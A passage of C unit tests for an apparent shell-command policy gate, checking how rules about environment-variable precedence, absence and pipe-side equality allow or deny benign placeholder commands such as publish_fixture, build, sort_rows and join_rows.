  add_command_pattern(commands, "probe");
  st_policy_t *owner = command_policy("publish_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  static const char spec[] = "PRIMARY:FALLBACK=on";
  sg_effect_rule_t rule = {
      .id = 60110,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ENV_EFFECTIVE_PRECEDENCE,
                .owner_policy = owner,
                .environment_precedence = spec,
                .environment_precedence_length = sizeof(spec) - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  check_with_limits(gate, "export PRIMARY=on FALLBACK=off && publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export PRIMARY=off FALLBACK=on && publish_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60110);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 60110);
  check_with_limits(gate,
                    "unset -v PRIMARY && export FALLBACK=on && publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export PRIMARY='' FALLBACK=on && publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "unset -v PRIMARY FALLBACK && publish_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60110);
  check_with_limits(gate, "export PRIMARY='' FALLBACK='' && publish_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60110);
  check_with_limits(gate, "export FALLBACK=on && publish_fixture", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60110);
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "export FALLBACK=off && publish_fixture", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export PRIMARY=off && publish_fixture", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60110);
  rule.action = SG_EFFECT_REQUIRE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(
      gate, "export PRIMARY=off FALLBACK=off && PRIMARY=on publish_fixture",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "export PRIMARY=off FALLBACK=on && PRIMARY='' publish_fixture",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "export PRIMARY=on FALLBACK=on && PRIMARY=$value publish_fixture",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60110);
  check_with_limits(
      gate, "export PRIMARY=on FALLBACK=on && PRIMARY+=x publish_fixture",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60110);
  check_with_limits(gate,
                    "if probe; then export PRIMARY=o'n'; else export "
                    "PRIMARY=\"on\"; fi && publish_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then export PRIMARY=on; else export "
                    "PRIMARY=off; fi && publish_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60110);
  check_with_limits(gate, "false && publish_fixture", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export PRIMARY=on <fixture || publish_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60110);
  shell_dep_limits_t uncaptured = limits;
  uncaptured.capture_launch_env = false;
  static const char inherited_source[] = "export PRIMARY=on && publish_fixture";
  CHECK(shell_dep_graph_parse(inherited_source, sizeof(inherited_source) - 1u,
                              "/project", &uncaptured, &graph) == SHELL_DEP_OK);
  sg_effect_result_t uncaptured_result;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK,
                                 &uncaptured_result) == SG_OK);
  CHECK(uncaptured_result.status == SG_EFFECT_UNKNOWN &&
        uncaptured_result.rule_id == 60110);
  check_with_limits(gate, "PRIMARY=on publish_fixture", &uncaptured,
                    SG_EFFECT_NO_MATCH, 0, 0);
  static const char wide[] = "PRIMARY:FALLBACK:THIRD:LAST=on";
  sg_effect_rule_t pair[] = {rule, rule};
  pair[0].first.environment_precedence = wide;
  pair[0].first.environment_precedence_length = sizeof(wide) - 1u;
  pair[1] = pair[0];
  pair[1].id = 60111;
  static const char reversed[] = "LAST:THIRD:FALLBACK:PRIMARY=on";
  pair[1].first.environment_precedence = reversed;
  pair[1].first.environment_precedence_length = sizeof(reversed) - 1u;
  CHECK(sg_gate_set_effect_rules(gate, pair, 2) == SG_OK);
  check_with_limits(
      gate,
      "unset -v PRIMARY FALLBACK THIRD && export LAST=on && publish_fixture",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate,
      "export PRIMARY='' FALLBACK='' THIRD=on LAST=off && publish_fixture",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60111);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  enum { many_count = 5000 };
  sg_effect_rule_t *many = malloc(many_count * sizeof(*many));
  CHECK(many);
  static const char changed[] = "PRIMARY:FALLBACK:THIRD:LAST=off";
  for (size_t j = 0; j < many_count; ++j) {
    many[j] = pair[0];
    many[j].id = 61000u + j;
  }
  many[many_count - 1].first.environment_precedence = changed;
  many[many_count - 1].first.environment_precedence_length =
      sizeof(changed) - 1u;
  CHECK(sg_gate_set_effect_rules(gate, many, many_count) == SG_OK);
  free(many);
  check_with_limits(
      gate,
      "unset -v PRIMARY FALLBACK THIRD && export LAST=on && publish_fixture",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 61000u + many_count - 1u);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  const char *invalid[] = {"PRIMARY=on",         "PRIMARY:=on",
                           "PRIMARY:PRIMARY=on", "1PRIMARY:FALLBACK=on",
                           "A:B:C:D:E=on",       "PRIMARY:FALLBACK",
                           "PRIMARY:FALLBACK="};
  sg_effect_rule_t edited = rule;
  for (size_t i = 0; i < sizeof(invalid) / sizeof(*invalid); ++i) {
    edited.first.environment_precedence = invalid[i];
    edited.first.environment_precedence_length = strlen(invalid[i]);
    CHECK(sg_gate_set_effect_rules(gate, &edited, 1) == SG_ERR_INVALID);
  }
  check_with_limits(gate, "PRIMARY=off publish_fixture", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60110);
  char copied[] = "PRIMARY:FALLBACK=urn:a=b";
  edited.first.environment_precedence = copied;
  edited.first.environment_precedence_length = sizeof(copied) - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &edited, 1) == SG_OK);
  memset(copied, 0, sizeof copied);
  check_with_limits(gate, "PRIMARY=urn:a=b publish_fixture", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_launch_environment_absence(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("build");
  add_command_pattern(commands, "export *");
  add_command_pattern(commands, "export -n *");
  add_command_pattern(commands, "unset -v *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "inspect");
  add_command_pattern(commands, "false");
  st_policy_t *worker = command_policy("build");
  add_command_pattern(commands, "command -- build");
  add_command_pattern(worker, "command -- build");
  add_command_pattern(commands, "command -- export *");
  add_command_pattern(commands, "builtin unset -v *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 611,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ENV_ABSENT,
                .environment_name = "TRACK",
                .environment_name_length = 5,
                .owner_policy = worker},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  check_with_limits(gate, "build", &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
                    611);
  check_with_limits(gate, "export TRACK=demo && build", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 611);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 611);
  check_with_limits(gate, "export TRACK='' && build", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 611);
  check_with_limits(gate, "unset -v TRACK && build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  check_with_limits(gate, "unset -v TRACK && false | [[ a == a ]] && build",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export TRACK=demo && false | [[ a == a ]] && build",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 611);
  check_with_limits(gate, "unset -v TRACK && [[ a == a ]] | build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export TRACK=demo && [[ a == a ]] | build", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 611);
  check_with_limits(gate, "unset -v TRACK && inspect | [[ a == a ]] && build",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "unset -v TRACK && command -- build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export TRACK=demo && command -- build", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 611);
  check_with_limits(gate, "unset -v TRACK; command -- build", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 611);
  check_with_limits(gate, "export -n TRACK && build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export TRACK=demo; build", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 611);
  check_with_limits(gate, "false && build", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export TRACK=demo && inspect", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "TRACK= build", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 611);
  check_with_limits(gate, "unset -v TRACK && TRACK=local build", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 611);
  check_with_limits(gate, "unset -v TRACK && OTHER=local build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export -n TRACK && inspect; TRACK=local build",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 611);
  check_with_limits(gate,
                    "if probe; then export TRACK=demo; else "
                    "unset -v TRACK; fi && build",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 611);

  check_with_limits(gate,
                    "if probe; then { unset -v TRACK && command -- build; };"
                    " else { export -n TRACK && command -- build; }; fi",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then { unset -v TRACK && command -- build; };"
                    " else { export TRACK=demo && command -- build; }; fi",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 611);
  sg_effect_rule_t many[128];
  for (size_t j = 0; j < sizeof many / sizeof *many; ++j) {
    many[j] = rule;
    many[j].id = 6000 + j;
  }
  CHECK(sg_gate_set_effect_rules(gate, many, 128) == SG_OK);
  check_with_limits(gate, "unset -v TRACK && build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  many[127].first.environment_name = "OTHER";
  many[127].first.environment_name_length = 5;
  CHECK(sg_gate_set_effect_rules(gate, many, 128) == SG_OK);
  check_with_limits(gate, "unset -v TRACK && build", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 6127);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  /* A legacy retained graph can prove a prefix, but not inherited absence. */
  const char retained[] = "unset -v TRACK && build";
  CHECK(shell_dep_graph_parse(retained, sizeof retained - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  sg_effect_result_t unavailable;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &unavailable) ==
        SG_OK);
  CHECK(unavailable.status == SG_EFFECT_UNKNOWN && unavailable.rule_id == 611);

  sg_effect_rule_t invalid = rule;
  invalid.first.environment_name = "TRACK=wrong";
  invalid.first.environment_name_length = 11;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.action = SG_EFFECT_RESTRICT_ON_MATCH;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, "TRACK=local build", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 611);

  sg_effect_rule_t combined[] = {
      {.id = 610,
       .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = worker},
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE_NO_COMMAND_RETRY},
      rule,
  };
  CHECK(sg_gate_set_effect_rules(gate, combined, 2) == SG_OK);
  check_with_limits(gate,
                    "if probe; then unset -v TRACK >receipt && build; "
                    "else unset -v TRACK && build; fi",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then unset -v TRACK >receipt || build; "
                    "else unset -v TRACK && build; fi",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 611);
  check_with_limits(gate,
                    "if probe; then unset -v TRACK && build; "
                    "else unset -v TRACK && build; fi",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then unset -v TRACK && build; "
                    "else export TRACK=demo && build; fi",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 611);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 611);

  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "command -- export TRACK=demo && build", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 611);
  check_with_limits(gate,
                    "command -- export TRACK=demo && "
                    "builtin unset -v TRACK && build",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then builtin unset -v TRACK && build; "
                    "else command -- export TRACK=demo && build; fi",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 611);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 611);
  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_pipe_environment_literal(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("sort_rows");
  add_command_pattern(commands, "join_rows");
  add_command_pattern(commands, "inspect");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *sort = command_policy("sort_rows");
  st_policy_t *join = command_policy("join_rows");
  sg_effect_rule_t rule = {
      .id = 153,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_PIPE_ENV_LITERAL,
      .first = {.kind = SG_EFFECT_COMMAND_ENV_LITERAL,
                .environment_assignment = "SORT_LOCALE=C",
                .environment_assignment_length = sizeof("SORT_LOCALE=C") - 1,
                .owner_policy = sort},
      .second = {.kind = SG_EFFECT_COMMAND_ENV_LITERAL,
                 .environment_assignment = "SORT_LOCALE=C",
                 .environment_assignment_length = sizeof("SORT_LOCALE=C") - 1,
                 .owner_policy = join},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "SORT_LOCALE=C sort_rows | SORT_LOCALE='C' join_rows",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "SORT_LOCALE=C sort_rows | join_rows", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 153);
  sg_effect_result_t got =
      check(gate, "SORT_LOCALE=C sort_rows | SORT_LOCALE=POSIX join_rows",
            SG_EFFECT_MATCH, SG_VERDICT_DENY, 153);
  CHECK(graph.edges[got.first_edge].type == SHELL_EDGE_PIPE &&
        graph.edges[got.first_edge].source_fd == 1 &&
        graph.edges[got.first_edge].target_fd == 0);
  CHECK(got.first_owner != got.second_owner);
  check(gate, "sort_rows | inspect; join_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "sort_rows | join_rows <fixture", SG_EFFECT_NO_MATCH, 0, 0);
  rule.second.environment_assignment = "SORT_LOCALE=X";
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.action = SG_EFFECT_REQUIRE_PIPE_ENV_EQUAL;
  rule.first.kind = SG_EFFECT_COMMAND_ENV_PREFIX;
  rule.first.environment_name = "SORT_LOCALE";
  rule.first.environment_name_length = sizeof("SORT_LOCALE") - 1;
  rule.second.kind = SG_EFFECT_COMMAND_ENV_PREFIX;
  rule.second.environment_name = "SORT_LOCALE";
  rule.second.environment_name_length = sizeof("SORT_LOCALE") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "SORT_LOCALE=POSIX sort_rows | SORT_LOCALE='POSIX' join_rows",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "SORT_LOCALE=C sort_rows | SORT_LOCALE=POSIX join_rows",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 153);
  check(gate, "SORT_LOCALE= sort_rows | SORT_LOCALE='' join_rows",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 153);
  check(gate, "SORT_LOCALE=C sort_rows | SORT_LOCALE=$locale join_rows",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 153);
  const sg_effect_rule_t combined[] = {
      {.id = 160,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_ENV_LITERAL,
                 .environment_assignment = "SORT_LOCALE=C",
                 .environment_assignment_length = sizeof("SORT_LOCALE=C") - 1,
                 .owner_policy = sort}},
      {.id = 161,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE_PIPE_ENV_EQUAL,
       .first = rule.first,
       .second = rule.second},
      {.id = 162,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE_PIPE_ENV_EQUAL,
       .first = {.kind = SG_EFFECT_COMMAND_ENV_PREFIX,
                 .environment_name = "SORT_OTHERX",
                 .environment_name_length = sizeof("SORT_OTHERX") - 1,
                 .owner_policy = sort},
       .second = {.kind = SG_EFFECT_COMMAND_ENV_PREFIX,
                  .environment_name = "SORT_OTHERX",
                  .environment_name_length = sizeof("SORT_OTHERX") - 1,
                  .owner_policy = join}},
  };
  CHECK(sg_gate_set_effect_rules(gate, combined, 3) == SG_OK);
  check(gate,
        "SORT_OTHERX=A SORT_LOCALE=C sort_rows | "
        "SORT_OTHERX=B SORT_LOCALE=C join_rows",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 162);
  check(gate,
        "SORT_OTHERX=A SORT_LOCALE=C sort_rows | "
        "SORT_OTHERX=A SORT_LOCALE=C join_rows",
        SG_EFFECT_NO_MATCH, 0, 0);
  const char shared_subjects[] = "SORT_OTHERX=A SORT_LOCALE=C sort_rows | "
                                 "SORT_OTHERX=A SORT_LOCALE=C join_rows";
  CHECK(shell_dep_graph_parse(shared_subjects, sizeof(shared_subjects) - 1,
                              "/project", NULL, &graph) == SHELL_DEP_OK);
  st_policy_stats_t sort_before, sort_after, join_before, join_after;
  st_policy_get_stats(sort, &sort_before);
  st_policy_get_stats(join, &join_before);
  sg_effect_result_t effect;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &effect) == SG_OK);
  st_policy_get_stats(sort, &sort_after);
  st_policy_get_stats(join, &join_after);
  CHECK(effect.status == SG_EFFECT_NO_MATCH);
  CHECK(sort_after.eval_count == sort_before.eval_count + 1);
  CHECK(join_after.eval_count == join_before.eval_count + 1);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  rule.second.environment_name = "SORT_OTHERX";
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(join);
  st_policy_free(sort);
  st_policy_free(commands);
}

static void test_pipe_environment_precedence(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("sort_rows");
  add_command_pattern(commands, "join_rows");
  add_command_pattern(commands, "inspect");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *sort = command_policy("sort_rows");
  st_policy_t *join = command_policy("join_rows");
  const sg_effect_rule_t rule = {
      .id = 164,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_PIPE_ENV_PRECEDENCE,
      .first = {.kind = SG_EFFECT_COMMAND_ENV_PRECEDENCE,
                .environment_precedence = "JOB_ALL:JOB_COLLATE:JOB_LANG",
                .environment_precedence_length =
                    sizeof("JOB_ALL:JOB_COLLATE:JOB_LANG") - 1u,
                .owner_policy = sort},
      .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = join},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "JOB_ALL=C sort_rows | JOB_ALL='C' join_rows", SG_EFFECT_NO_MATCH,
        0, 0);
  sg_effect_result_t evidence =
      check(gate, "JOB_ALL=C sort_rows | JOB_ALL=POSIX join_rows",
            SG_EFFECT_MATCH, SG_VERDICT_DENY, 164);
  CHECK(graph.edges[evidence.first_edge].type == SHELL_EDGE_PIPE &&
        graph.edges[evidence.first_edge].from == evidence.first_owner &&
        graph.edges[evidence.first_edge].to == evidence.second_owner);
  check(gate,
        "JOB_ALL='' JOB_COLLATE=C sort_rows | JOB_ALL= JOB_COLLATE=C join_rows",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "JOB_ALL='' JOB_COLLATE=C sort_rows | JOB_ALL= JOB_COLLATE=POSIX "
        "join_rows",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 164);
  check(gate,
        "JOB_ALL=C sort_rows | JOB_ALL= JOB_COLLATE='' JOB_LANG=C join_rows",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(
      gate,
      "JOB_ALL=C sort_rows | JOB_ALL= JOB_COLLATE='' JOB_LANG=POSIX join_rows",
      SG_EFFECT_MATCH, SG_VERDICT_DENY, 164);
  check(gate, "JOB_COLLATE=C sort_rows | JOB_ALL= JOB_COLLATE=C join_rows",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 164);
  check(gate, "JOB_ALL= JOB_LANG=C sort_rows | JOB_ALL=C join_rows",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 164);
  check(gate, "JOB_ALL=$unknown JOB_COLLATE=C sort_rows | JOB_ALL=C join_rows",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 164);
  check(gate, "JOB_ALL+= JOB_COLLATE=C sort_rows | JOB_ALL=C join_rows",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 164);
  check(gate,
        "JOB_ALL= JOB_COLLATE= JOB_LANG= sort_rows | "
        "JOB_ALL='' JOB_COLLATE='' JOB_LANG='' join_rows",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 164);
  check(gate,
        "JOB_ALL=wrong JOB_ALL= JOB_COLLATE=wrong JOB_COLLATE=C sort_rows | "
        "JOB_ALL=C join_rows",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "JOB_ALL= JOB_COLLATE=C JOB_ALL=different sort_rows | JOB_ALL=C "
        "join_rows",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 164);
  check(gate,
        "JOB_COLLATE=$unknown JOB_ALL=C sort_rows | "
        "JOB_ALL='' JOB_COLLATE=C JOB_LANG=$unknown join_rows",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "sort_rows | inspect; join_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "sort_rows | inspect | join_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "join_rows | sort_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "sort_rows | join_rows <fixture", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "sort_rows >sink | join_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "JOB_ALL_EXTRA=C sort_rows | JOB_ALL=C join_rows",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 164);
  check(gate, "JOB_A\\\nLL=C sort_rows | JOB_ALL=C join_rows",
        SG_EFFECT_NO_MATCH, 0, 0);
  static const char *const invalid_profiles[] = {
      "", "A", ":B", "A:", "A::B", "A:B:A", "9A:B", "A:B=C", "A:B:C:D:E"};
  sg_effect_rule_t invalid = rule;
  for (size_t j = 0; j < sizeof invalid_profiles / sizeof invalid_profiles[0];
       ++j) {
    invalid.first.environment_precedence = invalid_profiles[j];
    invalid.first.environment_precedence_length = strlen(invalid_profiles[j]);
    CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  }
  static const char embedded_nul[] = {'A', ':', 'B', 0, 'C'};
  invalid.first.environment_precedence = embedded_nul;
  invalid.first.environment_precedence_length = sizeof embedded_nul;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, "JOB_ALL=C sort_rows | JOB_ALL=POSIX join_rows", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 164);
  invalid = rule;
  invalid.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  sg_effect_rule_t maximum = rule;
  maximum.first.environment_precedence = "N1:N2:N3:N4";
  maximum.first.environment_precedence_length = sizeof("N1:N2:N3:N4") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &maximum, 1) == SG_OK);
  check(gate, "N1= N2= N3= N4=C sort_rows | N1=C join_rows", SG_EFFECT_NO_MATCH,
        0, 0);
  maximum.first.environment_precedence = "N1:N2";
  maximum.first.environment_precedence_length = sizeof("N1:N2") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &maximum, 1) == SG_OK);
  check(gate, "N1= N2=C sort_rows | N1=C join_rows", SG_EFFECT_NO_MATCH, 0, 0);
  char scratch_names[] = "JOB_ALL:JOB_COLLATE:JOB_LANG";
  sg_effect_rule_t copied = rule;
  copied.first.environment_precedence = scratch_names;
  CHECK(sg_gate_set_effect_rules(gate, &copied, 1) == SG_OK);
  memset(scratch_names, 'X', sizeof scratch_names - 1u);
  check(gate, "JOB_ALL=C sort_rows | JOB_ALL=C join_rows", SG_EFFECT_NO_MATCH,
        0, 0);
  sg_effect_rule_t rules[] = {rule, rule, rule};
  rules[0].id = 165;
  rules[0].outcome = SG_VERDICT_REVIEW;
  rules[1].id = 166;
  rules[1].outcome = SG_VERDICT_DENY_ESCALATE;
  rules[2].id = 167;
  rules[2].outcome = SG_VERDICT_DENY_ESCALATE;
  rules[1].second.owner_policy = sort;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "JOB_ALL=C sort_rows | JOB_ALL=X join_rows", SG_EFFECT_MATCH,
        SG_VERDICT_DENY_ESCALATE, 167);
  sg_deciding_policy_t deciding = sg_result_deciding_policy(&result);
  CHECK(deciding.kind == SG_DECIDING_POLICY_EFFECT &&
        deciding.effect_rule_id == 167);
  rules[0] = rule;
  rules[1] = rule;
  rules[1].id = 168;
  rules[1].first.environment_precedence = "JOB_COLLATE:JOB_ALL:JOB_LANG";
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate,
        "JOB_ALL=C JOB_COLLATE=alpha sort_rows | "
        "JOB_ALL=C JOB_COLLATE=beta join_rows",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 168);
  rules[1].action = SG_EFFECT_REQUIRE_PIPE_ENV_EQUAL;
  rules[1].first.kind = SG_EFFECT_COMMAND_ENV_PREFIX;
  rules[1].first.environment_name = "JOB_COLLATE";
  rules[1].first.environment_name_length = sizeof("JOB_COLLATE") - 1u;
  rules[1].second = rules[1].first;
  rules[1].second.owner_policy = join;
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate,
        "JOB_ALL=C JOB_COLLATE=alpha sort_rows | "
